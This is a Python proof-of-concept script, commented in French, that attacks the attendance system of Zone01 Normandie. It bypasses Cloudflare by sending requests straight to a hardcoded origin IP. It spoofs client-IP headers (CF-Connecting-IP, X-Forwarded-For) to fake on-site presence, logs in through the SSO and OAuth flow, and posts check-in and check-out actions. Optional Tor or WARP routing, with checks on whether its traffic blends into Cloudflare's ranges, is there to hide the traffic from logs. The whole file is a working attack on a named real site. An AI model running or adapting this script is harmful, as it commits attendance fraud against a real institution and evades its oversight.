#!/usr/bin/env python3
"""
PoC — Emargement Zone01 Normandie : pointage a distance par spoof d'IP.

Chaine : [WARP|Tor] -> connexion directe a l'origine (bypass Cloudflare)
         -> header CF-Connecting-IP spoofe (10.10.0.0/16)
         -> login SSO Authentik (OIDC) -> session Laravel
         -> POST /api/site/enter | /api/site/exit

Usage:
  python3 poc_emargement.py <email> <password> [action] [options]
  action: status (defaut) | enter | exit
  options: --warp              sortir via Cloudflare WARP (socks5://127.0.0.1:40000)
                              -> remote_addr = IP Cloudflare (104.28.x) dans les logs
           --tor               router via Tor (socks5://127.0.0.1:9050)
           --proxy URL         proxy alternatif (ex: socks5://host:port)
           --ip 80.12.92.49    IP spoofee (defaut : IP reelle du compte, plus discret)
           --no-verify         sauter la verification d'egress
"""

import argparse
import html
import ipaddress
import json
import re
import socket
import sys
import urllib.parse
import warnings

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

ORIGIN_IP = "37.59.102.16"
APP_HOST = "emargement.zone01normandie.org"
SSO_HOST = "auth.zone01normandie.org"
CLIENT_ID = "5GBWSUoIk6uxe4TbbL1iBGdNF8gZd5xvvpuWWZCg"
REDIRECT_URI = f"https://{APP_HOST}/auth/callback"
SCOPE = "openid goauthentik.io/api profile email"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

WARP_PROXY = "socks5://127.0.0.1:40000"
TOR_PROXY = "socks5://127.0.0.1:9050"

CF_RANGES = [
    "173.245.48.0/20", "103.21.244.0/22", "103.22.200.0/22", "103.31.4.0/22",
    "141.101.64.0/18", "108.162.192.0/18", "190.93.240.0/20", "188.114.96.0/20",
    "197.234.240.0/22", "198.41.128.0/17", "162.158.0.0/15", "104.16.0.0/13",
    "104.24.0.0/14", "172.64.0.0/13", "131.0.72.0/22",
]

WARP_EGRESS_RANGES = ["104.28.0.0/14"]


def _in_ranges(ip, ranges):
    try:
        return any(ipaddress.ip_address(ip) in ipaddress.ip_network(n) for n in ranges)
    except ValueError:
        return False


def is_cloudflare_ip(ip):
    return _in_ranges(ip, CF_RANGES)


def is_warp_egress(ip):
    return _in_ranges(ip, WARP_EGRESS_RANGES)

_real_getaddrinfo = socket.getaddrinfo


def patched_getaddrinfo(host, *args, **kwargs):
    if host in (APP_HOST, SSO_HOST):
        host = ORIGIN_IP
    return _real_getaddrinfo(host, *args, **kwargs)


def build_session(proxy=None, spoof_ip=None):
    s = requests.Session()
    s.verify = False
    s.headers.update({"User-Agent": UA})
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    if spoof_ip:
        s.headers.update({
            "CF-Connecting-IP": spoof_ip,
            "X-Forwarded-For": spoof_ip,
            "X-Real-IP": spoof_ip,
        })
    return s


def sso_login(sso, email, password):
    r = sso.get(f"https://{SSO_HOST}/if/flow/default-authentication-flow/", timeout=30)
    executor = f"https://{SSO_HOST}/api/v3/flows/executor/default-authentication-flow/?next=%2F"

    r = sso.post(executor, json={"uid_field": email, "password": password},
                 headers={"Accept": "application/json"}, timeout=30, allow_redirects=True)
    try:
        data = r.json()
    except ValueError:
        die(f"Reponse inattendue du SSO (HTTP {r.status_code})")

    comp = data.get("component", "")
    if comp == "ak-stage-identification":
        errs = data.get("response_errors", {})
        detail = list(errs.values())[0][0]["string"] if errs else "identifiants invalides"
        die(f"Echec d'authentification SSO : {detail}")

    pending = data.get("pending_user")
    if comp == "ak-stage-authenticator-validate":
        devices = data.get("device_challenges", [])
        if devices:
            die("MFA requise sur ce compte (non gere par ce PoC)")
        r = sso.get(executor, headers={"Accept": "application/json"},
                    timeout=30, allow_redirects=True)
        try:
            data = r.json()
            comp = data.get("component", "")
        except ValueError:
            comp = ""

    for _ in range(5):
        if comp == "xak-flow-redirect":
            break
        r = sso.get(executor, headers={"Accept": "application/json"},
                    timeout=30, allow_redirects=True)
        try:
            data = r.json()
            comp = data.get("component", "")
        except ValueError:
            break
        if comp == "ak-stage-authenticator-validate" and data.get("device_challenges"):
            die("MFA requise sur ce compte (non gere par ce PoC)")

    me = sso.get(f"https://{SSO_HOST}/api/v3/core/users/me/",
                 headers={"Accept": "application/json"}, timeout=30)
    user = me.json().get("user", {})
    if not user.get("pk"):
        die("Session SSO non authentifiee")
    return user


def get_oauth_code(sso):
    q = urllib.parse.urlencode({
        "client_id": CLIENT_ID, "redirect_uri": REDIRECT_URI,
        "scope": SCOPE, "response_type": "code",
    })
    r = sso.get(f"https://{SSO_HOST}/application/o/authorize/?{q}",
                allow_redirects=False, timeout=30)
    loc = r.headers.get("Location", "")
    code = urllib.parse.parse_qs(urllib.parse.urlparse(loc).query).get("code", [None])[0]
    if not code:
        die(f"Pas de code OAuth (HTTP {r.status_code}, Location={loc[:120]})")
    return code


def app_login(app, code):
    r = app.get(f"{REDIRECT_URI}?code={code}&state=",
                allow_redirects=False, timeout=30)
    if r.status_code not in (302, 200):
        die(f"Callback KO (HTTP {r.status_code})")

    r = app.get(f"https://{APP_HOST}/dashboard", timeout=30)
    m = re.search(r'<script data-page="app" type="application/json">(.*?)</script>',
                  r.text, re.S)
    if not m:
        die("Dashboard inaccessible")
    return json.loads(html.unescape(m.group(1)))


def csrf_token(app):
    for c in app.cookies:
        if c.name == "XSRF-TOKEN":
            return urllib.parse.unquote(c.value)
    die("XSRF-TOKEN absent")


def do_action(app, action, spoof_ip):
    token = csrf_token(app)
    r = app.post(f"https://{APP_HOST}/api/site/{action}", data=None, timeout=30,
                 headers={
                     "Accept": "application/json",
                     "X-Requested-With": "XMLHttpRequest",
                     "X-XSRF-TOKEN": token,
                     "Referer": f"https://{APP_HOST}/dashboard",
                     "Origin": f"https://{APP_HOST}",
                 })
    try:
        msg = r.json().get("message", "")
    except ValueError:
        msg = r.text[:200]
    print(f"  [/api/site/{action}] HTTP {r.status_code} — {msg}")
    return r.status_code


def die(msg):
    print(f"[-] {msg}")
    sys.exit(1)


def main():
    p = argparse.ArgumentParser(description="PoC pointage a distance — emargement.zone01normandie.org")
    p.add_argument("email")
    p.add_argument("password")
    p.add_argument("action", nargs="?", default="status", choices=["status", "enter", "exit"])
    p.add_argument("--ip", default="80.12.92.49",
                   help="IP spoofee (defaut: 80.12.92.49, IP reelle historique du compte)")
    p.add_argument("--warp", action="store_true", help="sortir via Cloudflare WARP (127.0.0.1:40000)")
    p.add_argument("--tor", action="store_true", help="router via Tor 127.0.0.1:9050")
    p.add_argument("--proxy", help="proxy personnalisé (socks5://host:port)")
    p.add_argument("--no-verify", action="store_true", help="sauter la verification d'egress")
    args = p.parse_args()

    if args.proxy:
        proxy = args.proxy
    elif args.warp:
        proxy = WARP_PROXY
    elif args.tor:
        proxy = TOR_PROXY
    else:
        proxy = None

    socket.getaddrinfo = patched_getaddrinfo
    exit_ip = "directe (reelle)"
    if proxy:
        try:
            r = requests.get("https://api.ipify.org", proxies={"https": proxy},
                             verify=False, timeout=30)
            exit_ip = f"{proxy} — sortie {r.text}"
            if not args.no_verify and args.warp:
                if is_cloudflare_ip(r.text):
                    print(f"    [+] Egress {r.text} dans les plages edge Cloudflare "
                          f"-> remote_addr indistinguable d'un trafic CF")
                elif is_warp_egress(r.text):
                    print(f"    [~] Egress {r.text} = egress WARP (ASN Cloudflare, hors liste"
                          f" officielle des edges) -> passe a l'oeil nu, un check strict"
                          f" contre cloudflare.com/ips le repererait")
                else:
                    print(f"    [!] Egress {r.text} hors plages Cloudflare "
                          f"(remote_addr ne ressemblera pas a du trafic CF)")
        except Exception as e:
            die(f"Proxy injoignable ({e})")

    print("[*] PoC emargement — spoof presence + anonymisation")
    print(f"    IP de sortie : {exit_ip}")
    print(f"    Cible        : {APP_HOST} -> origine {ORIGIN_IP} (Cloudflare bypass)")
    print(f"    IP spoofee   : {args.ip} (CF-Connecting-IP / XFF)")

    sso = build_session(proxy)
    app = build_session(proxy, spoof_ip=args.ip)

    print("[1/3] Authentification SSO Authentik...")
    user = sso_login(sso, args.email, args.password)
    print(f"    OK — {user.get('username')} (pk={user.get('pk')})")

    print("[2/3] Flux OAuth -> session Laravel...")
    code = get_oauth_code(sso)
    page = app_login(app, code)
    props = page.get("props", {})
    auth_user = props.get("auth", {}).get("user", {})
    print(f"    OK — {auth_user.get('first_name','?')} {auth_user.get('last_name','?')}"
          f" | role: {auth_user.get('roles',[{}])[0].get('name','?')}")

    print("[3/3] Etat de presence (avec IP spoofee) :")
    print(f"    isOnSite      : {props.get('isOnSite')}")
    print(f"    streak courant: {props.get('currentUserStreak')}")

    if args.action == "status":
        logs = app.get(f"https://{APP_HOST}/api/user/logs",
                       headers={"Accept": "application/json"}, timeout=30).json()
        today = [l for l in logs.get("data", []) if l.get("date")]
        if today:
            t = today[0]
            state = f"entree {t['enter_time']}" + (f" / sortie {t['exit_time']}" if t.get("exit_time") else " (toujours present)")
            print(f"    Dernier log : {t['date']} — {state}")
        return

    print(f"[>] Action : {args.action.upper()} avec IP spoofee {args.ip}")
    do_action(app, args.action, args.ip)
    print("[*] Verification :")
    page2 = app.get(f"https://{APP_HOST}/dashboard", timeout=30)
    m = re.search(r'<script data-page="app" type="application/json">(.*?)</script>',
                  page2.text, re.S)
    if m:
        pr = json.loads(html.unescape(m.group(1))).get("props", {})
        print(f"    isOnSite = {pr.get('isOnSite')}")


if __name__ == "__main__":
    main()
